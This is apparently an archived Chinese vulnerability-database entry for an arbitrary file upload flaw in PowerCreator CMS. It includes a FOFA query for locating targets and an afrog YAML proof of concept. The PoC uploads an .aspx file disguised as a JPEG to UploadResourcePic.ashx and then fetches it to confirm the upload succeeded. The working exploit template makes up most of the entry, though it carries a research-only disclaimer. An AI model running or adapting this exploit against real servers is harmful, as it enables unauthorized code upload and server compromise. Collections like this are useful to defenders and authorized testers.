---
title: 'powercreator-arbitrary-file-upload: Powercreator Arbitrary file upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Powercreator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/powercreator-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/fE97lWVIunPjnD3v0ME71RFjXZdceniK3r1f7nEdg5qN_pBZjynvC2EUZPUW2v_AI3HVlQl1ko2sIuI1SKe2A2FOc9ZC3LAmeA
references:
- https://github.com/emadshanab/goby-poc/blob/main/PowerCreator-CMS-Arbitrary-File-Upload.json
- https://s4e.io/tools/powercreator-cms-remote-code-execution
- https://github.com/adysec/POC/blob/main/wpoc/PowerCreator/PowerCreator%E6%8E%A5%E5%8F%A3UploadResourcePic.ashx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-07290
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PowerCreatorCms/PowerCreatorCms%E4%BB%BB%E6%84%8F%E4%B8%8A%E4%BC%A0/
- https://avd.aliyun.com/detail?id=AVD-2021-898676
- https://cn-sec.com/archives/2980924.html
- https://www.ddpoc.com/DVB-2024-7459.html
---

# powercreator-arbitrary-file-upload: Powercreator Arbitrary file upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fE97lWVIunPjnD3v0ME71RFjXZdceniK3r1f7nEdg5qN_pBZjynvC2EUZPUW2v_AI3HVlQl1ko2sIuI1SKe2A2FOc9ZC3LAmeA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Powercreator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PowerCreator CMS 任意文件上传漏洞fofa: app="PowerCreator-CMS"

## PoC

```yaml
id: powercreator-arbitrary-file-upload

info:
  name: Powercreator Arbitrary file upload
  author: MrP01ntSun(https://github.com/MrPointSun)
  severity: high
  verified: true
  description: |-
    PowerCreator CMS 任意文件上传漏洞
    fofa: app="PowerCreator-CMS"
  tags: powercreator,upload,asp
  created: 2023/10/18

set:
  rand: randomInt(1000, 9999)
  content: randomLowercase(8)
  randname: randomLowercase(4)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /upload/UploadResourcePic.ashx?ResourceID={{rand}}
      headers:
        Content-Disposition: form-data;name="file1";filename="{{randname}}.aspx";
        Content-Type: multipart/form-data; boundary=---------------------------WebKitFormBoundary{{rboundary}}
      body: "\
        -----------------------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file1\"; filename=\"{{randname}}.aspx\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{content}}\r\n\
        -----------------------------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b".ASPX")
    output:
      search: '"(?P<path>.+?).ASPX".bsubmatch(response.body)'
      path: search["path"]
  r1:
    request:
      method: GET
      path: /ResourcePic/{{path}}.ASPX
    expression: response.status == 200 && response.body.bcontains(bytes(content))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_powercreator-arbitrary-file-upload-powercreator-arbitrary-file-upload.yaml`](../../pocs/2025/2025_powercreator-arbitrary-file-upload-powercreator-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/powercreator-arbitrary-file-upload.yaml
- https://github.com/emadshanab/goby-poc/blob/main/PowerCreator-CMS-Arbitrary-File-Upload.json
- https://s4e.io/tools/powercreator-cms-remote-code-execution
- https://github.com/adysec/POC/blob/main/wpoc/PowerCreator/PowerCreator%E6%8E%A5%E5%8F%A3UploadResourcePic.ashx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-07290
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PowerCreatorCms/PowerCreatorCms%E4%BB%BB%E6%84%8F%E4%B8%8A%E4%BC%A0/
- https://avd.aliyun.com/detail?id=AVD-2021-898676
- https://cn-sec.com/archives/2980924.html
- https://www.ddpoc.com/DVB-2024-7459.html
